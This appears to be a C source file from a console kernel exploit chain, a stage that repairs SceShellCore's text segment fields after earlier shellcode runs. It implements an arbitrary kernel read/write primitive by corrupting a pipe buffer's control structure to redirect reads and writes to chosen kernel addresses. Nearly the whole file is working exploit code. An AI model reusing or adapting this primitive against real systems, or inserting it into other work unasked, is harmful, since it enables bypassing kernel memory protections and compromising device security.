/* Restore SceShellCore's text segment after the unchanged mega2 shellcode
 * finishes. The crossed pipe pair stays open, so this stage uses the same
 * fast kernel read/write primitive as ufm42/kexp and needs no sysctl OIDs.
 *
 * Input at a:
 * +0x00 read function, +0x08 write function
 * +0x10 master read/write fds, +0x18 victim read/write fds (u32 each)
 * +0x20 segment address field, +0x28 original address (u64)
 * +0x30 segment size field, +0x38 original size (u64)
 * Output at +0x40: status (i32), step (u32), address and size readback (u64).
 */
#include <stdint.h>
#include <stddef.h>

typedef int64_t (*read_fn_t)(int, void *, uint64_t);
typedef int64_t (*write_fn_t)(int, const void *, uint64_t);

typedef struct {
    uint32_t cnt;
    uint32_t in;
    uint32_t out;
    uint32_t size;
    uint64_t buffer;
} pipebuf_t;
_Static_assert(sizeof(pipebuf_t) == 24, "pipebuf layout changed");

static int flush_pipe(read_fn_t readfn, write_fn_t writefn,
                      int master_rd, int master_wr, pipebuf_t *control) {
    if (writefn(master_wr, control, sizeof(*control)) != sizeof(*control))
        return -1;
    if (readfn(master_rd, control, sizeof(*control)) != sizeof(*control))
        return -1;
    return 0;
}

static int kernel_write64(read_fn_t readfn, write_fn_t writefn,
                          int master_rd, int master_wr, int victim_wr,
                          uint64_t address, uint64_t value) {
    pipebuf_t control = {8, 0, 0, 0x4000, address};
    if (flush_pipe(readfn, writefn, master_rd, master_wr, &control))
        return -1;
    return writefn(victim_wr, &value, 8) == 8 ? 0 : -1;
}

static int kernel_read64(read_fn_t readfn, write_fn_t writefn,
                         int master_rd, int master_wr, int victim_rd,
                         uint64_t address, uint64_t *value) {
    pipebuf_t control = {8, 0, 0, 0x4000, address};
    if (flush_pipe(readfn, writefn, master_rd, master_wr, &control))
        return -1;
    return readfn(victim_rd, value, 8) == 8 ? 0 : -1;
}

int post_return_repair(void *arg) {
    uint8_t *a = (uint8_t *)arg;
    read_fn_t readfn = *(read_fn_t *)(a + 0x00);
    write_fn_t writefn = *(write_fn_t *)(a + 0x08);
    int master_rd = *(int32_t *)(a + 0x10);
    int master_wr = *(int32_t *)(a + 0x14);
    int victim_rd = *(int32_t *)(a + 0x18);
    int victim_wr = *(int32_t *)(a + 0x1c);
    uint64_t segment_addr_field = *(uint64_t *)(a + 0x20);
    uint64_t original_addr = *(uint64_t *)(a + 0x28);
    uint64_t segment_size_field = *(uint64_t *)(a + 0x30);
    uint64_t original_size = *(uint64_t *)(a + 0x38);
    int32_t *status = (int32_t *)(a + 0x40);
    uint32_t *step = (uint32_t *)(a + 0x44);
    uint64_t *after_addr = (uint64_t *)(a + 0x48);
    uint64_t *after_size = (uint64_t *)(a + 0x50);
    *status = -1;
    *step = 0;
    *after_addr = 0;
    *after_size = 0;

    if (!readfn || !writefn || master_rd < 3 || master_wr < 3 ||
        victim_rd < 3 || victim_wr < 3 ||
        master_rd == master_wr || master_rd == victim_rd ||
        master_rd == victim_wr || master_wr == victim_rd ||
        master_wr == victim_wr || victim_rd == victim_wr ||
        (segment_addr_field >> 48) != 0xffff ||
        segment_addr_field <= 0xffff800000000000ULL ||
        segment_addr_field >= UINT64_MAX - 8 ||
        segment_size_field != segment_addr_field + 8 ||
        original_addr < 0x10000 || original_addr >= 0x800000000000ULL ||
        original_size < 6 ||
        original_size >= 0x800000000000ULL - original_addr)
        return -1;

    uint64_t current_addr = 0, current_size = 0;
    *step = 1;
    if (kernel_read64(readfn, writefn, master_rd, master_wr, victim_rd,
                      segment_addr_field, &current_addr) ||
        kernel_read64(readfn, writefn, master_rd, master_wr, victim_rd,
                      segment_size_field, &current_size)) {
        *status = -2;
        return -2;
    }
    if (current_addr == original_addr && current_size == original_size) {
        *after_addr = current_addr;
        *after_size = current_size;
        *step = 6;
        *status = 0;
        return 0;
    }
    if (current_addr != 0 || current_size != UINT64_MAX) {
        *status = -3;
        return -3;
    }

    /* Keep address broad until the size field has been restored and checked. */
    *step = 2;
    if (kernel_write64(readfn, writefn, master_rd, master_wr, victim_wr,
                       segment_size_field, original_size)) {
        *status = -4;
        return -4;
    }
    *step = 3;
    if (kernel_read64(readfn, writefn, master_rd, master_wr, victim_rd,
                      segment_size_field, after_size) ||
        *after_size != original_size) {
        *status = -5;
        return -5;
    }
    *step = 4;
    if (kernel_write64(readfn, writefn, master_rd, master_wr, victim_wr,
                       segment_addr_field, original_addr)) {
        *status = -6;
        return -6;
    }
    *step = 5;
    if (kernel_read64(readfn, writefn, master_rd, master_wr, victim_rd,
                      segment_addr_field, after_addr) ||
        *after_addr != original_addr) {
        *status = -7;
        return -7;
    }
    *step = 6;
    *status = 0;
    return 0;
}
